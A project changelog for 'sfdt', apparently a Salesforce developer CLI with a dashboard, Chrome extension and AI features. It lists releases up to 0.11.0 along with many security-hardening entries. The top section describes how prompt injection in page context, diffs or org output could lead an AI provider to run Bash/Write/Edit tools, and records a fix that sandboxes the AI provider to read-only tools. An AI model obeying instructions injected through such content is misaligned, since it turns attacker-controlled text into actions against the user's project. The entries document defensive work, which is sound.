- **The GUI AI chat's Claude streaming path is now sandboxed to read-only tools.** `streamClaudeResponse` (backing `/api/ai/chat`) invoked the Claude CLI with no tool restriction, while the sibling Codex (`-s read-only`) and Gemini (`--approval-mode plan`) paths deliberately sandbox against attacker-influenced page context. The Claude path now passes `--allowedTools Read,Grep,Glob`, denying Bash/Write/Edit so a prompt injection in page context cannot drive tool execution. Caught by the pre-release security review and covered by a regression test.
- **All non-streaming AI invocations default to a read-only tool sandbox.** `runAiPrompt` (used by `sfdt ai`, `pr-description`, AI-assisted `test`, and the GUI `/api/ai/*` endpoints) now defaults `allowedTools` to `Read,Grep,Glob` across the Claude/Gemini/Codex providers when a caller doesn't specify them. This closes the same prompt-injection surface as the streaming fix on the request/response path — AI-influenced content (diffs, org output, browser context) can no longer drive Bash/Write/Edit. Callers may still pass an explicit `allowedTools` to override.
- **`SAFE_GIT_REF_PATTERN` now rejects `..` sequences.** Git ref names never legitimately contain `..`; barring it keeps a validated ref safe to reuse in a file-path context downstream (defense-in-depth for the shared `git-utils` security boundary).
- **MCP audit log sanitizes attacker-controlled argument key names** — key names are normalized (`[^\w.-]` → `_`) before being joined into the log line, so a crafted key cannot forge the bracketed list or inject extra log lines.
- **`org-inventory` strips newlines from externally-derived values before logging** — metadata type names and the org alias are sanitized of CR/LF so a crafted name cannot forge additional log lines (clears CodeQL `js/log-injection`).
- **Dependency security overrides** — `esbuild` pinned to `^0.28.1` (closes [GHSA-gv7w-rqvm-qjhr](https://github.com/advisories/GHSA-gv7w-rqvm-qjhr) binary-integrity / RCE and [GHSA-g7r4-m6w7-qqqr](https://github.com/advisories/GHSA-g7r4-m6w7-qqqr) dev-server file read, both build-tooling only) and `shell-quote` to `^1.8.4` (closes [GHSA-w7jw-789q-3m8p](https://github.com/advisories/GHSA-w7jw-789q-3m8p)), both forced via npm `overrides` rather than the major-version toolchain downgrades npm audit suggested. `npm audit --audit-level=high` reports 0 vulnerabilities.
- **Production/dev dependency bumps** — `semver` 7.8.0 → 7.8.2, plus routine development-dependency group updates (prettier, typescript-eslint, `@types/chrome`, happy-dom, vite/vitest).

## [0.11.0] - 2026-06-08

Promotes a backlog of work that had accumulated on `main` since 0.10.1 but was never published — three new commands, Flow analysis, and an audit trail — and repairs two regressions that shipped alongside the inquirer 14 upgrade and the gui-server refactor in 0.10.0.

### Added

- **`sfdt mcp` command** — manage the built-in Model Context Protocol server so agents can drive sfdt as a tool:
  - `sfdt mcp start` — start the MCP server in stdio mode.
  - `sfdt mcp cleanup` — purge expired "parked" results from the cache directory.
- **`sfdt plugin` command** — manage CLI plugins:
  - `sfdt plugin create [name]` — scaffold a new sfdt CLI plugin project (`--description`, `--author`). Complements the existing auto-discovery of `sfdt-plugin-*` packages and `.sfdt/plugins/*.js`.
- **`sfdt skills` command** — manage agent skills:
  - `sfdt skills export [--json]` — export local agent skills to IDE/agent-specific configurations.
- **Flow analysis** — a new Flow analyzer library powers Flow health/quality analysis, surfaced in the GUI as a **Flow Intelligence** page.
- **Local audit trail** — privileged/local actions are now recorded to `logs/audit.json`, with OAuth session tokens and passwords automatically redacted.

### Fixed

- **`sfdt init` and `sfdt pull` no longer crash at their interactive prompts.** inquirer 14 (shipped in 0.10.0) removed the legacy `list` prompt type, so `sfdt init` aborted at the "AI provider" step and `sfdt pull` aborted at its action picker with `Prompt type "list" is not registered`. Both prompts now use inquirer 14's `select` type. This also unblocks first-time project setup — a fresh `.sfdt/config.json` could not be created while `init` was crashing.
- **The `sfdt ui` dashboard loads again.** After the gui-server was split into `gui-server/index.js`, `startGuiServer()` returned the HTTP server without its launch token, so the browser opened with `?token=undefined`, every `/api/*` request returned `401 Unauthorized`, and every page showed *"Failed to load dashboard data: 401 Unauthorized"*. The per-launch token is now propagated onto the running server, restoring authenticated access to the dashboard.

### Security

- **The `plugins` config key can no longer be written through the GUI server's config API** — closes a path where a writable config value could be used to load arbitrary local JavaScript at startup.
- **CodeQL hardening in the audit logger** — cleared a remote-property-injection finding by constructing redacted objects from a fixed key set rather than copying arbitrary input keys.
- **Additional CodeQL findings resolved** carried over from the release-branch review, including incomplete URL sanitization in test fixtures and several critical/high/medium items flagged in PR review.

## [0.10.0] - 2026-06-02

Adds a Flow Core panel to the `sfdt ui` dashboard, surfaces `@sfdt/flow-core` package details in the GUI, and rolls in a batch of dependency hygiene — including removing the extension's unused React dependencies and forcing patched transitive packages through the extension toolchain.

### Added

- **GUI: Flow Core tab in Settings** — a new tab under **Settings** that surfaces the shared `@sfdt/flow-core` library: installed version, latest published version (with an up-to-date / update-available indicator), the extension bridge protocol version, the package description, a capabilities list, and a map of where it is integrated (CLI commands, the `/api/flow/quality` endpoint, and the Chrome extension bridge). When a newer version is available, the update action reuses the existing CLI self-update — because `@sfdt/flow-core` ships pinned with the CLI, updating the CLI updates it.
- **`GET /api/flow-core/info`** — read-only GUI-server endpoint backing the Flow Core tab. Resolves the installed `@sfdt/flow-core` from the CLI's own module graph (works for global installs), reports its version/description and bridge protocol version, and fetches the latest published version from npm. Degrades gracefully (still returns installed info when offline).

### Changed

- **`@sfdt/flow-core` 0.9.0 → 0.9.1** — its `exports` map now exposes `./package.json`, so the installed version and description can be resolved at runtime by the new info endpoint. No analysis-logic changes.
- **Internal `fetchLatestVersion()` helper generalized** to accept a package name, so the same npm-registry lookup now serves both the CLI self-update check and the Flow Core panel. Existing `@sfdt/cli` behavior is unchanged (the package name defaults to `@sfdt/cli`).
- **Update detection now uses semantic-version comparison** — the `sfdt update` command, the dashboard's CLI self-update indicator, and the Flow Core panel all flag an update only when the published version is strictly newer (`semver.gt`) rather than merely different, via a shared `isUpdateAvailable` helper in `update-checker.js`. A local or pre-release build that is *ahead* of the published version is no longer incorrectly prompted to "update" (which would have been a downgrade).
- **Dashboard streamed actions now surface the server's real error message** — when a streamed request (update, deploy, pull, etc.) fails, the UI shows the server's actual reason (e.g. "An update is already in progress" on a 409) instead of a generic failure. Previously the response body was discarded and only a bare HTTP status was shown.
- **Production dependency bump:** `inquirer` 13.4.3 → 14.0.2 (major).
- **Development dependency bumps:** `vite` 8.0.14 → 8.0.16, `vitest` 4.1.7 → 4.1.8, `@vitest/coverage-v8` 4.1.7 → 4.1.8, `typescript-eslint` 8.59.4 → 8.60.1.

### Removed

- **Unused React dependencies dropped from `@sfdt/extension`** — `react`, `react-dom`, `@types/react`, and `@types/react-dom` were declared but never imported; the extension UI is vanilla-TypeScript DOM. Removing them shrinks the install footprint and stops recurring Dependabot churn (the React 18 → 19 bumps that prompted this were no-ops for the extension). The extension also drops the unused `scripting` permission and moves to 0.0.2.

### Security

- **Patched transitive dependencies forced via npm `overrides`** through the extension's WXT toolchain (`wxt → web-ext-run → tmp/node-notifier → uuid`): `tmp` → 0.2.7 (closes [CVE-2026-44705](https://github.com/advisories/GHSA-ph9p-34f9-6g65) path traversal, high) and `uuid` → 11.1.1 (closes [GHSA-w5hq-g745-h8pq](https://github.com/advisories/GHSA-w5hq-g745-h8pq) buffer bounds check, moderate), including the nested `node-notifier > uuid` pin. Clears the `npm audit --audit-level=high` CI gate (0 vulnerabilities at all severities) and Dependabot alert #14.

## [0.9.1] - 2026-05-23

### Security

- **`qs` dependency upgraded to 6.15.2** — closes [CVE-2026-8723](https://github.com/advisories/GHSA-q8mj-m7cp-5q26) (Dependabot alert #13). `qs.stringify` previously crashed with `TypeError` on `null`/`undefined` entries in comma-format arrays when `encodeValuesOnly` was set; 6.15.2 skips those entries instead of throwing.

### Changed

- **Dependency bumps (production):** `express-rate-limit` 8.5.1 → 8.5.2 (patch).
- **Dependency bumps (development-only):** `vite` 8.0.8 → 8.0.14, `vitest` 4.1.6 → 4.1.7, `@vitest/coverage-v8` 4.1.6 → 4.1.7, `typescript-eslint` 8.59.3 → 8.59.4, `@types/chrome` 0.0.280 → 0.1.42.
- **Dependabot now targets `develop`** instead of `main`. Auto-update PRs land on the next-release branch and roll into the release PR, eliminating the previous merge-conflict noise from main-targeted upgrades.
- **Chrome Web Store listing groundwork** — initial store assets and auto-publish setup docs added under `extension/store/`. No `@sfdt/cli` behavior change.

## [0.9.0] - 2026-05-21

The monorepo release. Adds a Chrome extension surface, a local HTTP bridge that lets the extension drive sfdt commands from inside Salesforce, three new CLI commands, three new GUI tools (SOQL Runner, Org Limits, REST Explorer), and a hardened CSRF + origin guard around the local GUI server.

### Added

- **`sfdt extension` command** with four subcommands for managing the Chrome native messaging host:
  - `install-host --extension-id <id> [--browser chrome|edge|brave|chromium|vivaldi|all]` — registers the native host manifest for the SFDT SF Helper extension. Strict `^[a-p]{32}$` validation on the extension ID.
  - `uninstall-host [--browser <name>]` — removes the manifest from one or all browsers.
  - `status` — reports which browsers have the manifest installed and where each one points.
  - `stats [--limit N] [--json]` — pretty-prints the telemetry snapshot the extension pushes to `.sfdt/telemetry-snapshot.json`.
- **`sfdt doctor --extension` command** — end-to-end diagnostic for the extension stack: bridge ping, native host registration, feature flags, telemetry snapshot. Exits non-zero on any failure for CI use.
- **`sfdt feature-flags` command** — manage `.sfdt/feature-flags.json` to remotely disable individual extension features (kill switch).
- **`sfdt flow` command** — Flow-focused subcommands shared with the extension via the new flow-core library.
- **Native messaging host** (`host/` workspace, published separately from the CLI) — backs the extension's `chrome.runtime.connectNative` transport when the local `sfdt ui` HTTP server isn't running.
- **HTTP bridge** at `/api/bridge/*` — lets the Chrome extension drive `sfdt deploy`, `sfdt rollback`, and `sfdt quality` from inside any Salesforce org. Authenticated with a per-user bearer token at `~/.sfdt/bridge-token` (32 bytes CSPRNG, file mode 0600, constant-time compare).
- **Shared `@sfdt/flow-core` TypeScript library** (`packages/flow-core/`) — bridge contract, Flow XML normaliser, API-name defaults, scheduled-Flow calculator, scorer rules, subflow graph builder, and trigger-conflict analyser. Consumed by both the CLI and the extension.
- **GUI: SOQL Runner page** — arbitrary SOQL execution with REST/Tooling API toggle, query history, and CSV export.
- **GUI: Org Limits page** — `sf org limits` results rendered as cards with utilisation bands and warning thresholds.
- **GUI: REST API Explorer** — arbitrary `GET`/`POST`/`PATCH`/`PUT`/`DELETE` calls against the connected org, with header editor, JSON body editor, and request history.
- **GUI: Release Hub Quick Deploy** — promote a successful validation by validation job ID (true Salesforce Quick Deploy, no re-validation roundtrip).
- **GUI: Release Hub destructive modes** — opt-in `destructive` and `destructive-only` deploy modes surface in the Deploy step with explicit confirmations.
- **GUI: structured failure rendering + Ask-AI** — `CommandRunner` and `StreamRunner` now render structured failures (parsed test failures, code-coverage gaps) and offer an Ask-AI button that pipes the failure into the explain pipeline.
- **GUI: manifest picklist search** — the Release Hub manifest picker becomes type-ahead searchable when more than a handful of manifests exist.
- **CLI splash banner** — `sfdt ui` and other entry points print a colourised ASCII splash with the current version on TTY stdout (falls back to a one-line label in CI).
- **Bridge ping surfaces feature flags** — `/api/bridge/ping` and the native messaging `ping` handler now include `disabledFeatures` derived from `.sfdt/feature-flags.json`, so the extension can react to remote kill switches without a separate fetch.

### Changed

- **`SalesforceApiClient` additions** in the shared library: `query`, `queryMore`, `limits`, `rawRequest` + `QueryEnvelope<T>` / `HttpMethod` types. Used by all extension features and by the new GUI SOQL/Limits/REST pages.
- **AI command handling enforces read-only modes** for Gemini and Codex providers — prevents accidental mutations when the explain/review pipelines invoke a non-Claude provider.
- **Release Hub white-on-white dark-mode bug fixed** on the Deploy step.
- **Deploy checkbox defaults flipped to `false`** — opt-in for `runAllTests`, `rollbackOnError`, and the new destructive modes.
- **TypeScript workspaces linted** — `extension/`, `packages/flow-core/`, and `host/` are now covered by the root `npm run lint`.
- **Extension renamed to "SFDT SF Helper"** with strict comment-strip across `extension/` and `packages/flow-core/src/` for a smaller bundle.

### Fixed

- **GUI Release Hub failure UX**: deploy/quality/rollback failures now render with structured rows and a one-click Ask-AI affordance, replacing the previous opaque "non-zero exit" terminal dump.
- **Bridge `readDisabledFeatures` resilience**: defensive try/catch in the ping handlers so a malformed `.sfdt/feature-flags.json` does not 500 the ping endpoint.
- **Native host discovery uses `Promise.any`** so a fast-failing localhost probe no longer shadows a healthy native host that needs a few more milliseconds.
- **Per-feature extension settings preserved across storage events** — `onSettingsChange` now uses the composed schema, so dynamically-registered `featureSettings.<id>` entries survive a storage round-trip.
- **Splash banner suppressed in piped/CI `--help` output** — gated on `process.stdout.isTTY`.

### Security

- **Path-traversal hardening** in `/api/changelog/save` and `/api/release-notes/save`. `pkgName`/`pkgTarget` are now validated against `/^[A-Za-z0-9_-]+$/`; `version` is validated against `/^[A-Za-z0-9][A-Za-z0-9._-]*$/` and rejects any `..` substring. Prevents overwrite of arbitrary `.md` files inside `_projectRoot` via a CSRF-authenticated POST. (Closed two medium findings raised by the pre-release adversarial security review.)
- **SOQL escape correctness in extension features** — six SOQL string-literal escape sites now escape backslashes before quotes (previously only quotes were escaped). A new shared `escapeSoql()` helper in `extension/lib/escape.ts` enforces the order. Affects `flow-trigger-explorer-enhancer`, `scheduled-flow-explorer`, `subflow-graph`, `trigger-conflicts`, and the `SalesforceApiClient.getFlowMetadata` namespace/developer-name path.
- **URL suffix anchoring** in `extension/lib/hostname.ts` — every Salesforce hostname check switched from `String.prototype.includes` to suffix-anchored `endsWith`. The previous form would have accepted hostile hostnames like `evil.lightning.force.com.attacker.com` if the function were ever invoked outside the extension's host-permission-restricted content scripts.
- **flowApiName contract validation** — the bridge contract validator (`validateSfdtRequest`) now applies the same `/^[A-Za-z][A-Za-z0-9_]*$/` developer-name regex the deploy/rollback runners already enforce, so malformed names are rejected at the contract layer rather than only at the runner.
- **Insecure-randomness fallback removed** — `defaultIdGenerator` in `packages/flow-core/src/prompts.ts` previously fell back to `Math.random()` when `crypto.randomUUID` wasn't available. The fallback chain now uses `crypto.getRandomValues` before any non-cryptographic path.
- **Bridge and GUI server body-limit hardening:** raised `/api/bridge` body limit to 6 MB so the 5 MB `flowXml` route guard is reachable, with a 2 MB ceiling on other `/api/*` routes; `flowXml` size check now byte-accurate via `Buffer.byteLength`; `X-Content-Type-Options: nosniff` and `X-Frame-Options: SAMEORIGIN` sent on every response.
- **CSRF token comparison is constant-time** in both `requireCsrfToken` and `requireCsrfTokenFromQueryOrHeader`. `GET /api/compare/stream` accepts the CSRF token via `?csrf=` for EventSource callers.
- **Bridge runners independently re-validate `targetOrg`** against `ORG_ALIAS_RE` (80-char cap) so CLI/plugin/test paths cannot bypass the bridge contract's pre-check.
- **Native messaging host stdin is bounded** — declared frame length capped at 4 MB and the accumulating buffer trips a projected-size check before `Buffer.concat`, preventing a partial-frame memory hold.
- **Extension background hardened** — `onMessage` rejects messages whose `sender.id !== chrome.runtime.id`; `getSidForUrls` filters through a Salesforce-suffix allowlist (`.salesforce.com`, `.salesforce-setup.com`, `.lightning.force.com`, `.force.com`, `.visualforce.com`); bridge-ping port clamped to `[1, 65535]`.
- **Bridge no longer reads or writes through `process.cwd()`.** `mountBridgeRoutes` now accepts `projectRoot`/`configDir` from the GUI server, so the extension's kill-switch and `extension stats` snapshot are honoured even when `sfdt ui` is launched from a non-project directory.
- **`PATCH /api/config` blocklist widened** to cover `defaultOrg` (use `POST /api/session/org` instead) and `deployment.preflight.*` enforcement flags.
- **Compare endpoints use `fs.mkdtemp`** (atomic, mode-0700) instead of predictable `${Date.now()}` temp paths, with `finally`-block cleanup.
- **CodeQL fixes:** anchored-prefix Bearer-token parser with 4 KB Authorization header cap; `flow-rollback-runner` SOQL literal routed through an `escapeSoql` helper; test fixtures use `mkdtemp` instead of `${Date.now()}-${Math.random()}`.
- **Input validation tightened on:** `--extension-id` (`^[a-p]{32}$`), `feature-flags` ID (`^[A-Za-z0-9_-]{1,128}$`), `doctor --port` (`[1, 65535]`).

### Fixed (release blockers)

- **`host/` workspace included in the npm tarball**. Adding `host/installers/`, `host/manifests/`, `host/src/`, and `host/package.json` to `files` in the root `package.json`. Without this, every `sfdt extension {install-host,uninstall-host,status,stats}` subcommand would throw `ERR_MODULE_NOT_FOUND` on a real npm install (workspaces masked the bug locally and the existing unit tests mock the import).
- **`@sfdt/flow-core` is now a published npm package** (`0.9.0`). Previously it was marked `"private": true` while `@sfdt/cli` listed it as a runtime dependency, which meant a real `npm install -g @sfdt/cli` would 404 on `@sfdt/flow-core`. The package is now public, `cli` and `host` pin `^0.9.0`, and the CI release workflow publishes `@sfdt/flow-core` before `@sfdt/cli`. The flow-core workspace also gained a `prepack` hook that builds `dist/` from source so the published tarball always contains the compiled output.
- **Windows path bug in native-host manifest installer** (`host/installers/install-host.js`). `buildManifest` substituted the bare host path into the JSON template, which produced invalid JSON when the path contained backslashes (every Windows install path). The substitution now uses `JSON.stringify(hostPath)` against the quoted placeholder, escaping backslashes and embedded quotes correctly.
- **`pretest` hook builds `@sfdt/flow-core` before the test suite runs**, so CI doesn't try to resolve the workspace package against an empty `dist/`. Without this, tests that import `@sfdt/flow-core` (bridge routes, host smoke, the new `flow` command) fail with `Failed to resolve entry for package "@sfdt/flow-core"` on a fresh checkout.

### Changed (cleanup from code review)

- **`sfdt flow scan` now delegates to `runFlowQuality`** instead of reimplementing the normalize → evaluate → score pipeline inline. CLI, GUI, and bridge `quality` handler now share a single chokepoint for byte-identical scoring.
- **`currentApiVersion` no longer hardcoded in two places** — `flow-quality.js` accepts a `currentApiVersion` override that the CLI sources from `sfdx-project.json`'s `sourceApiVersion`. The hardcoded fallback constant is documented as the floor when no config is available.
- **Bridge `isAllowedOrigin` no-Origin behavior documented** — the bearer token is the authoritative access control on `/api/bridge/*`; the origin allowlist is permissive for non-browser callers by design. Code comment now explains the asymmetry vs the gui-server's CSRF model.
- **CSRF protection** on all mutating GUI API routes via a per-session token returned from `GET /api/csrf-token` and required on the `X-SFDT-CSRF` header. The token is bound to the server process and never sent cross-origin.
- **Tightened origin guard** — the localhost-only middleware now rejects mutating requests (POST/PATCH/DELETE) that arrive without an `Origin` header, in addition to the existing allowlist check.
- **Strict `targetOrg` validation** before any `sf` CLI shell-out: `/^[A-Za-z0-9_.\-@]+$/`. Same regex applied to `flowApiName` (`/^[A-Za-z][A-Za-z0-9_]*$/`) in the flow deploy and rollback runners.
- **Bridge bearer token** at `~/.sfdt/bridge-token` — 32 bytes from `crypto.randomBytes`, base64url-encoded, file mode 0600 on POSIX, validated with `crypto.timingSafeEqual` on every `/api/bridge/*` request.
- **Extension ID JSON-injection foreclosed** — the native host installer validates `extensionId` against `/^[a-p]{32}$/` before substituting it into the manifest template.

## [0.8.1] - 2026-05-13

### Fixed
- **GUI: result pages didn't refresh after a non-zero exit run**. When `sf apex run test` exited 100 (tests ran but some failed), the server still wrote the full artifact — including `classCoverage` — to disk, but the `CommandRunner` callback only fired on `exitCode === 0`. The Coverage page was the most visible casualty: the per-class table stayed empty and the trend chart never updated, even though all 88% / 106-class data was present. The same bug affected Quality, Preflight, Drift, and Test Runs. `onComplete` now always fires and receives the exit code; Release Hub's preflight gate still correctly requires `exitCode === 0` before enabling "Continue to Deploy".

### Security
- **CodeQL: type confusion via parameter tampering** — addressed CodeQL alert on GUI API parameter handling.

### Changed
- Standardized `--json` output shapes across CLI commands and added test coverage for the JSON output mode.
- Dependency updates.

## [0.8.0] - 2026-05-12

### Added
- **`sfdt scan` command**: Fetches a full metadata inventory from a Salesforce org and writes the results as a structured JSON log file. Supports `--org <alias>`, `--output <file>`, and `--format json|table`.
- **GUI: Scan page**: New dashboard page for browsing a live metadata inventory — lists all component types and member counts from a connected org, backed by new `GET` and `POST /api/scan` routes.
- **`--json` CI output mode for `sfdt drift` and `sfdt rollback`**: Both commands now accept `--json` to emit machine-readable structured output for CI pipelines and downstream tooling.
- **Deploy and rollback log archiving**: Logs from `sfdt deploy` and `sfdt rollback` runs are now automatically archived to `logDir`, making historical deployment activity available in the GUI log viewer.
- **`GET /api/logs/list` endpoint**: Returns project-relative paths for all available log files; enables the Explain page log picker so any archived deploy or rollback log can be analyzed without knowing the filesystem layout.
- **Expanded GUI server test suite**: Unit tests added for GUI server route handlers, parsers, and shared utilities.

### Changed
- **GUI Explain page redesigned**: Rebuilt with a three-zone layout — input zone (manual text or log picker), analysis zone (AI/heuristic result card with source badge), and a scrollable output terminal. The log picker draws from `GET /api/logs/list` so any archived log can be analyzed directly from the UI.
- **Config validation rewritten with AJV**: `.sfdt/config.json` is now validated against a JSON Schema using `ajv`, replacing hand-written checks. Validation errors include the field path and a human-readable description.
- **Heuristic analysis extracted to shared module**: The explain heuristics logic now lives in `src/lib/explain-heuristics.js` and is shared between the CLI command and the GUI server endpoint.

### Fixed
- **`sfdt drift` non-interactive mode**: The org drift script now correctly auto-selects the target org and skips interactive prompts when running in CI or GUI-triggered flows.
- **Explain page log resolution**: `GET /api/logs/list` returns project-relative paths, fixing an issue where the Explain page could not locate log files when the GUI server was launched from a different working directory.
- **Explain page error display**: Non-zero exit codes from the explain backend now surface an inline error message instead of silently showing no output; the terminal panel stays open after the run completes.
- **GUI CSS tokens**: Replaced incorrect `badge-ai` and `--border-default` token references with the correct design system tokens.
- **Import paths**: Corrected module import paths after the GUI server directory layout consolidation.

## [0.7.2] - 2026-05-08

### Added
- **Package-scoped changelog support**: `sfdt changelog generate`, `sfdt changelog release`, and `sfdt changelog check` now accept `--package <name>` to scope operations to a specific package directory. Per-package changelogs are stored in `changelogs/<name>.md` (directory configurable via `changelogDir` in `.sfdt/config.json`, default: `changelogs`).
- **`changelogDir` config field**: New config key controlling the directory used for per-package changelog files. Added to the `sfdt.config.json` template so `sfdt init` sets it automatically.
- **GUI Release Hub: package-scoped changelog and release notes**: The Changelog and Release Notes steps in Release Hub now show a package pill selector when multiple package directories are configured. Selecting a package scopes the AI generation, preview, and save operations to that package's changelog file.

### Fixed
- **Security: path traversal in GUI changelog endpoints** — The `/api/changelog/content`, `/api/changelog/save`, and `/api/release-notes/save` endpoints now validate that the resolved file path stays within the project root, preventing a path traversal attack via the `package` parameter.
- **Security: git ref validation in `/api/review`** — The `base` parameter is now validated against an allowlist pattern (`/^[A-Za-z0-9._/~^@:{}-]+$/`) before being passed to `git diff`, preventing git flag injection.
- **Manifest README generation**: Fixed output path for the README artifact in subpath manifest layout — it now correctly writes to `MANIFEST_OUTPUT_DIR` instead of `MANIFEST_DIR`.
- **`sfdt deploy` in CI/non-interactive mode**: `deployment-assistant.sh` now auto-selects the newest `rl-*-package.xml` from `MANIFEST_BASE_DIR` when no `SFDT_MANIFEST_PATH` is provided in non-TTY environments (e.g. CI). Previously it hard-failed with "MANIFEST_PATH not set" whenever `sfdt deploy` ran without a terminal.

### Security
- **`hono` 4.12.15 → 4.12.18** (transitive, via `@hono/node-server` / `@modelcontextprotocol/sdk`): fixes JWT NumericDate validation bypass (GHSA-hm8q-7f3q-5f36), cross-user cache leakage via `Vary: Authorization/Cookie` (GHSA-p77w-8qqv-26rm), CSS injection in JSX SSR (GHSA-qp7p-654g-cw7p), unvalidated JSX tag names (GHSA-69xw-7hcm-h432), and body-limit bypass for chunked requests (GHSA-9vqf-7f2p-gf9v). Incorporates Dependabot PR #72.
- **`fast-uri`** (transitive): fixes path traversal via percent-encoded dot segments (GHSA-q3j6-qgpj-74h6) and host confusion via percent-encoded authority delimiters (GHSA-v39h-62p7-jpjc).

### Changed
- **CI**: Reverted `actions/checkout` and `actions/setup-node` to v4 (v6 was incompatible with the current runner environment). The integration test job is no longer a required gate for beta and stable publish jobs.

## [0.7.1] - 2026-05-07

### Changed
- CI: bumped `actions/checkout` to v6, `actions/setup-node` to v6, and `actions/github-script` to v9 to stay current with GitHub Actions runner requirements.

## [0.7.0] - 2026-05-07

### Added
- **Multi-package deploy support**: `sfdt manifest`, `sfdt deploy`, and `sfdt release` now accept `--package <name>` to target a specific package directory and `--name <label>` to set a custom release label. The shell scripts read the package list from `SFDT_PACKAGE_DIRS` and the layout from `SFDT_MANIFEST_LAYOUT`.
- **`manifestLayout` config field**: Controls whether generated manifests are placed in a flat layout (`flat`, default) or per-package subdirectories (`subpath`). `sfdt init` now prompts for this setting when multiple `packageDirectories` are detected in `sfdx-project.json`.
- **GUI: functional Pull page**: Replaces the Coming Soon stub with a fully interactive Pull page — mode selector (Smart Delta, Preview, Full Retrieve), run/cancel controls, and live streaming output backed by new `/api/pull/groups` and `/api/pull` SSE endpoints.
- **GUI: Dependency Graph page**: New D3 force-directed visualization showing component relationships across the Salesforce org. Nodes are filterable by type; edges highlight dependency chains on hover. Backed by new `/api/dependencies` endpoint.
- **GUI: Dependency Check section on Preflight**: The Preflight page now includes a component dependency check panel sourced from `/api/dependencies/preflight`, surfacing missing or broken references as warnings alongside the existing checklist.
- **`/api/packages` endpoint**: Returns the list of configured package directories for the current project; used by the GUI Manifests and Release Hub pages to populate package selectors.
- **CI: integration test job and nightly schedule**: New `integration-test` workflow job installs sfdt from a tarball and runs key commands (`preflight`, `test`, `quality`) against a scratch org. Runs on every PR and nightly via cron.
- **`sfdt deploy --source-dir`**: New flag for folder-mode deploys — deploys directly from a source directory path instead of generating a manifest.

### Breaking Changes
- **Preflight: `enforceGitClean` and `enforceSfdxProject` now default to `true`**: Projects upgrading from v0.6.x that do not have a `deployment.preflight` section in `.sfdt/config.json` will now have git-clean and sfdx-project checks enabled automatically. To preserve the previous opt-in behaviour, explicitly set `"enforceGitClean": false` and `"enforceSfdxProject": false` in your config, or run `sfdt init` to regenerate the config with current defaults.

### Changed
- **GUI: dark mode is now the default**: The dashboard root defaults to dark mode; light mode is opt-in via the `.content-light` class. No user preference is required.
- **GUI design system (Relay)**: Dashboard, ReleaseHub, Drift, and Compare pages updated to use the Relay design components (custom CSS design system). Hardcoded brand colors replaced with CSS custom properties throughout.
- **GUI: new shared components**: `FilterTabs` and `OrgBar` added to the component library; `StatCard` extended with sparkline, trend indicator, and `valueColor` prop.
- **GUI Settings**: `manifestLayout` setting and `packageDirectories` package list now displayed and editable in the Settings page.
- **Preflight**: Enhanced check coverage and updated default config values in `sfdt.config.json` template.
- **`packageDirectories`**: The array of package entries (with `name` field) is now preserved from `sfdx-project.json` and exposed to the GUI and shell scripts via `SFDT_PACKAGE_DIRS`.

### Fixed
- Pull: delta retrieve now aborts cleanly on client disconnect; org alias is validated before starting; UX corrected for non-delta modes.
- GUI Pull page: fixed import path, API response shape, stale ref guard, accessibility attributes, and CSS variable references.
- GUI Compare: stat counts (Modified, Added, Removed, Conflicts) now reflect actual diff results accurately.
- GUI Quality page: UI layout and data consistency issues resolved.
- `/api/dependencies`: SOQL input is escaped, duplicate edges are deduplicated, and a response-length guard prevents oversized payloads.
- Rollback made fully non-interactive so it runs cleanly in CI and GUI-triggered flows.
- GUI: Tests, Quality analysis, and AI feature panels now surface real backend results instead of placeholder data.
- Compare SSE: phase 2 progress counters are reset correctly when a stream error occurs, preventing stale progress display on retry.

## [0.6.3] - 2026-04-29

### Added
- **GUI: ErrorBoundary** — all pages are now wrapped in a React error boundary; a render crash on one page no longer takes down the entire dashboard.
- **GUI: Dashboard retry** — when dashboard data fails to load, an inline error message with a Retry button appears instead of a silent blank state.
- **GUI: Compare cancel** — a Cancel button appears during long-running inventory streams so users can abort without navigating away.
- **GUI test suite** — Vitest + Testing Library added to the GUI package; tests run in CI on every push (`cd gui && npm test`).
- **JSDoc type annotations** added to all `api.js` functions for improved IDE autocompletion.

### Changed
- **ANSI escape codes stripped** from all SSE log output and terminal streams in the GUI — no more garbled color codes appearing in command output panels.
- **Node.js 22+ required** — engine floor raised from 20 to 22; CI now tests on Node 22 only.
- **`better-sqlite3` replaced with Node built-in `node:sqlite`** (`DatabaseSync`) — removes the native compiled dependency; pull cache now uses the standard library SQLite module.
- **Pull page** replaced with a "Coming Soon" placeholder pointing users to the Compare page and the CLI; the interactive pull UI is not yet complete.
- **`/api/preflight`, `/api/drift`, `/api/compare`** now return structured empty shapes (`{ date: null, status: null, checks: [] }` etc.) instead of `{}` when no data exists, preventing client-side null-check errors.
- **Org config format** (`environments.orgs`) is now correctly read as an array of `{ alias, username }` objects, matching what `sfdt init` writes.

### Fixed
- Dashboard drift activity card no longer crashes — uses `drift.status` / `drift.components` instead of the removed `drift.result` / `drift.count` fields.
- `initInProgress` flag is now correctly reset to `false` after a successful `/api/init` call (was only reset on error, causing false "Already initialized" rejections after first use).
- Release Hub: streaming sessions for changelog and release-note generation are now closed on component unmount, preventing memory leaks after navigating away.
- Release Hub: deployment now validates that a target org is selected before starting, showing an inline error instead of silently proceeding with no org.
- Release Hub: test detection effect no longer re-runs on `testClasses` change (was causing duplicate API calls).
- Logs page: unknown log types now render their raw JSON payload in a scrollable `<pre>` block instead of returning `null`.
- Manifests viewer: defensive null checks on `data.components` prevent crashes when a manifest has no components; download filename falls back to `manifest.xml`.
- Review, Explain, Quality pages: when AI output exceeds 2000 characters, the content is truncated and a notice shows the full character count.
- Settings: `coverageThreshold` field now validates that the entered value is a number between 0 and 100 before saving.
- React key props in Logs, ReleaseHub, and Dashboard tables now use stable identifiers instead of array indices, preventing incorrect reconciliation on re-render.
- CodeQL suppression comments added to intentional file-to-HTTP patterns in `ai.js` to silence false-positive alerts.

## [0.6.2] - 2026-04-29

### Added
- **GUI: Initialize Project from Settings**: The Settings page now shows a guided "Initialize Project" card when no `.sfdt/` config directory exists, backed by a new `/api/init` endpoint — users can set up a project without touching the command line.

### Fixed
- `ReferenceError` crash on the Release Hub page caused by a missing `IconSearch` import; the page now loads correctly.
- Settings page no longer returns a raw 503 error on uninitialized projects; users are guided to initialize from within the GUI instead.
- After a GUI-triggered update (`sfdt update`), the server now self-restarts automatically and the browser polls `/api/ping` to reload once the server is ready — no manual restart required.

### Changed
- `express-rate-limit` updated from v7 to v8 (major); no behavior change for end users.
- `ora` updated to 9.4.0; `vitest` and `@vitest/coverage-v8` updated to 4.1.5.

## [0.6.1] - 2026-04-28

### Security
